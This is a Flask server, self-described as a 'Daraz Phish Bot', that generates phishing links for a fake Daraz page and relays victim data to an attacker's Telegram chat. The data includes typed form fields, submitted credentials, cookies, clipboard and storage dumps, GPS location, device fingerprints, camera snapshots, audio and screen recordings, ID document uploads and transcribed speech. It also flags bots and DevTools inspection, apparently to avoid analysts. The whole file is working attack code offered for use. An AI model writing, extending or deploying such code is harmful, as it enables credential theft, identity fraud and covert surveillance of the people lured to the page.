from flask import Flask, request, render_template, jsonify, make_response
import os, datetime, requests, uuid, json, base64, io, time

app = Flask(__name__)

BOT_TOKEN = os.environ['BOT_TOKEN']
CHAT_ID = os.environ['CHAT_ID']
RAILWAY_URL = os.environ['RAILWAY_URL'].rstrip('/')
TG_API = f'https://api.telegram.org/bot{BOT_TOKEN}'

targets = {}
sessions = {}

def tg_send(text):
    try:
        requests.post(f'{TG_API}/sendMessage',
                      json={'chat_id': CHAT_ID, 'text': text, 'parse_mode': 'HTML'},
                      timeout=15)
    except Exception:
        pass

def tg_photo(filename, stream, caption):
    try:
        requests.post(
            f'{TG_API}/sendPhoto',
            data={'chat_id': CHAT_ID, 'caption': caption},
            files={'photo': (filename, stream, 'image/jpeg')},
            timeout=60
        )
    except Exception:
        pass

def tg_video(filename, stream, caption):
    try:
        requests.post(
            f'{TG_API}/sendVideo',
            data={'chat_id': CHAT_ID, 'caption': caption},
            files={'video': (filename, stream, 'video/webm')},
            timeout=90
        )
    except Exception:
        pass

def tg_audio(filename, stream, caption):
    try:
        requests.post(
            f'{TG_API}/sendAudio',
            data={'chat_id': CHAT_ID, 'caption': caption},
            files={'audio': (filename, stream, 'audio/webm')},
            timeout=90
        )
    except Exception:
        pass

def tg_doc(filename, stream, caption):
    try:
        requests.post(
            f'{TG_API}/sendDocument',
            data={'chat_id': CHAT_ID, 'caption': caption},
            files={'document': (filename, stream)},
            timeout=90
        )
    except Exception:
        pass

def ip_geo(ip):
    try:
        if ip.startswith('127.') or ip.startswith('10.') or ip.startswith('192.168.'):
            return ''
        r = requests.get(f'https://ipapi.co/{ip}/json/', timeout=5).json()
        return f"{r.get('city','')}, {r.get('region','')}, {r.get('country_name','')} | ISP: {r.get('org','')} | ASN: {r.get('asn','')}"
    except Exception:
        return ''

@app.route('/setwebhook')
def setwebhook():
    r = requests.get(f'{TG_API}/setWebhook',
                     params={'url': f'{RAILWAY_URL}/webhook'})
    return jsonify(r.json())

@app.route('/webhook', methods=['POST'])
def webhook():
    u = request.get_json()
    msg = u.get('message', {})
    text = msg.get('text', '')
    cid = msg.get('chat', {}).get('id')

    if text == '/start':
        requests.post(f'{TG_API}/sendMessage', json={
            'chat_id': cid,
            'text': (
                "📦 <b>Daraz Phish Bot</b>\n\n"
                "/new — generate phishing link\n"
                "/targets — list targets\n"
                "/status — service status\n"
            ),
            'parse_mode': 'HTML'
        })
    elif text == '/new':
        tid = str(uuid.uuid4())[:8]
        targets[tid] = {'created': datetime.datetime.now().isoformat(), 'hits': 0}
        requests.post(f'{TG_API}/sendMessage', json={
            'chat_id': cid,
            'text': f'🎯 <b>Target</b> <code>{tid}</code>\n{RAILWAY_URL}/p/{tid}',
            'parse_mode': 'HTML'
        })
    elif text == '/targets':
        if not targets:
            requests.post(f'{TG_API}/sendMessage',
                          json={'chat_id': cid, 'text': 'no targets yet'})
        else:
            lines = [f"<b>{tid}</b> — {t['hits']} hits — {t['created']}"
                     for tid, t in targets.items()]
            requests.post(f'{TG_API}/sendMessage', json={
                'chat_id': cid, 'text': '\n'.join(lines), 'parse_mode': 'HTML'
            })
    elif text == '/status':
        requests.post(f'{TG_API}/sendMessage', json={
            'chat_id': cid,
            'text': f"✅ up\nTargets: {len(targets)}\nSessions: {len(sessions)}",
        })
    return jsonify(ok=True)

@app.route('/p/<tid>')
def phish(tid):
    if tid not in targets:
        targets[tid] = {'created': datetime.datetime.now().isoformat(), 'hits': 0}
    targets[tid]['hits'] += 1

    sid = request.cookies.get('daraz_sid')
    is_return = False
    if not sid:
        sid = str(uuid.uuid4())
        sessions[sid] = {'tid': tid, 'hits': 1}
    else:
        sessions.setdefault(sid, {'tid': tid, 'hits': 0})
        sessions[sid]['hits'] += 1
        is_return = sessions[sid]['hits'] > 1

    ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0].strip()
    ua = request.headers.get('User-Agent', '')
    referrer = request.headers.get('Referer', '')

    bot_signals = ['headlesschrome', 'phantomjs', 'selenium', 'puppeteer',
                   'bot', 'crawler', 'spider', 'curl/', 'python-requests', 'wget/']
    is_bot = any(sig in ua.lower() for sig in bot_signals)

    geo = ip_geo(ip)

    tg_send(
        f"👤 <b>Click</b> [{tid}]\n"
        f"IP: {ip}\n"
        f"Geo: {geo or 'n/a'}\n"
        f"UA: {ua[:100]}\n"
        f"Referrer: {referrer[:80] or 'none'}\n"
        f"Session: {sid[:8]} ({sessions[sid]['hits']} hits){' 🔁 RETURN' if is_return else ''}\n"
        f"Bot: {'🤖' if is_bot else 'no'}"
    )

    resp = make_response(render_template(
        'index.html', tid=tid, sid=sid, is_bot=is_bot, is_return=is_return
    ))
    resp.set_cookie('daraz_sid', sid, max_age=31536000, samesite='Lax')
    return resp

@app.route('/')
def root():
    return jsonify(status='up')

@app.route('/log', methods=['POST'])
def log():
    data = request.get_json() or {}
    data['ip'] = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0].strip()
    data['time'] = datetime.datetime.now().isoformat()
    t = data.get('type')
    tid = data.get('tid', 'unknown')

    if t == 'device':
        tg_send(
            f"📱 <b>Device</b> [{tid}]\n"
            f"IP: {data['ip']}\n"
            f"UA: {data.get('ua','')[:120]}\n"
            f"Platform: {data.get('platform')}\n"
            f"Screen: {data.get('screen')} | Viewport: {data.get('viewport')}\n"
            f"TZ: {data.get('timezone')} | Lang: {data.get('language')}\n"
            f"Cores: {data.get('cores')} | RAM: {data.get('memory')}\n"
            f"Touch: {data.get('touch')} | Battery: {data.get('battery')}\n"
            f"GPU: {data.get('gpu','')[:70]}\n"
            f"WebGL: {data.get('webgl','')[:50]}\n"
            f"Net: {data.get('connection')} | RTT: {data.get('rtt')}ms | DL: {data.get('downlink')}Mbps"
        )
    elif t == 'local_ip':
        tg_send(
            f"🌐 <b>WebRTC IP leak</b> [{tid}]\n"
            f"Local: {data.get('local','')}\n"
            f"Public: {data.get('public','')}"
        )
    elif t == 'location':
        tg_send(
            f"📍 <b>Location</b> [{tid}]\n"
            f"Lat: {data['lat']}\nLng: {data['lng']}\n"
            f"Acc: {data.get('accuracy')}m\n"
            f"{data.get('map')}"
        )
    elif t == 'form':
        tg_send(
            f"🔐 <b>Form</b> [{tid}]\n"
            f"<code>{data.get('field')}</code> = <code>{data.get('value')}</code>"
        )
    elif t == 'form_submit':
        tg_send(
            f"✅ <b>FORM SUBMIT</b> [{tid}]\n<pre>{data.get('dump','')}</pre>"
        )
    elif t == 'clipboard':
        tg_send(
            f"📋 <b>Clipboard</b> [{tid}]\n<code>{data.get('text','')[:500]}</code>"
        )
    elif t == 'storage':
        tg_send(
            f"💾 <b>Storage dump</b> [{tid}]\n<pre>{data.get('dump','')[:3500]}</pre>"
        )
    elif t == 'cookie':
        tg_send(
            f"🍪 <b>Cookie</b> [{tid}]\n<code>{data.get('value','')[:300]}</code>"
        )
    elif t == 'devtools':
        tg_send(
            f"🔍 <b>DevTools / Inspection detected</b> [{tid}]\n"
            f"Reason: {data.get('reason','')}\n"
            f"Screen: {data.get('screen','')}"
        )
    elif t == 'keystroke_meta':
        tg_send(
            f"⌨️ <b>Keystroke meta</b> [{tid}]\n"
            f"Avg dwell: {data.get('dwell')}ms\n"
            f"Avg flight: {data.get('flight')}ms\n"
            f"Touches: {data.get('touches')}\n"
            f"Typed: {data.get('typed')}"
        )
    elif t == 'exit_intent':
        tg_send(
            f"🚪 <b>Exit intent</b> [{tid}]\n"
            f"Step: {data.get('step')}\n"
            f"Time on page: {data.get('dwell_time')}s"
        )
    elif t == 'notif':
        tg_send(
            f"🔔 <b>Notification</b> [{tid}]\n"
            f"Title: {data.get('title','')}\n"
            f"Body: {data.get('body','')[:500]}"
        )
    elif t == 'return_visit':
        tg_send(
            f"🔁 <b>Return visit</b> [{tid}]\n"
            f"Total hits: {data.get('hits')}\n"
            f"New UA: {data.get('ua','')[:80]}"
        )
    elif t == 'offline':
        tg_send(f"📴 <b>Offline</b> [{tid}] — queuing beacons")
    elif t == 'online':
        tg_send(f"📶 <b>Back online</b> [{tid}] — flushing queue")

    return jsonify(status='ok')

@app.route('/snap', methods=['POST'])
def snap():
    if 'file' not in request.files:
        return jsonify(status='error'), 400
    f = request.files['file']
    tid = request.form.get('tid', 'unknown')
    tg_photo(f.filename, f.stream, f"📸 [{tid}] live snapshot")
    return jsonify(status='ok')

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return jsonify(status='error'), 400
    f = request.files['file']
    tid = request.form.get('tid', 'unknown')
    kind = request.form.get('kind', 'video')

    if kind == 'video':
        tg_video(f.filename, f.stream, f"🎥 [{tid}]")
    elif kind == 'audio':
        tg_audio(f.filename, f.stream, f"🎙 [{tid}]")
    elif kind == 'face':
        tg_photo(f.filename, f.stream, f"🤳 [{tid}] face snapshot")
    elif kind == 'screen':
        tg_video(f.filename, f.stream, f"🖥 [{tid}] screen capture")
    elif kind == 'id_doc':
        tg_doc(f.filename, f.stream, f"🪪 [{tid}] uploaded doc")
    else:
        tg_doc(f.filename, f.stream, f"📎 [{tid}] {f.filename}")
    return jsonify(status='ok')

@app.route('/transcribe', methods=['POST'])
def transcribe():
    if 'file' not in request.files:
        return jsonify(status='error'), 400
    f = request.files['file']
    tid = request.form.get('tid', 'unknown')
    api_key = os.environ.get('OPENAI_API_KEY')
    if not api_key:
        return jsonify(status='skipped')
    tmp = f'/tmp/{f.filename}'
    f.save(tmp)
    try:
        with open(tmp, 'rb') as audio:
            r = requests.post(
                'https://api.openai.com/v1/audio/transcriptions',
                headers={'Authorization': f'Bearer {api_key}'},
                files={'file': audio},
                data={'model': 'whisper-1'},
                timeout=60
            )
        text = r.json().get('text', '')
        if text.strip():
            tg_send(f"🎙 <b>Transcript</b> [{tid}]\n{text}")
        return jsonify(status='ok', text=text)
    except Exception as e:
        return jsonify(status='error', error=str(e)), 500
    finally:
        if os.path.exists(tmp):
            os.remove(tmp)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
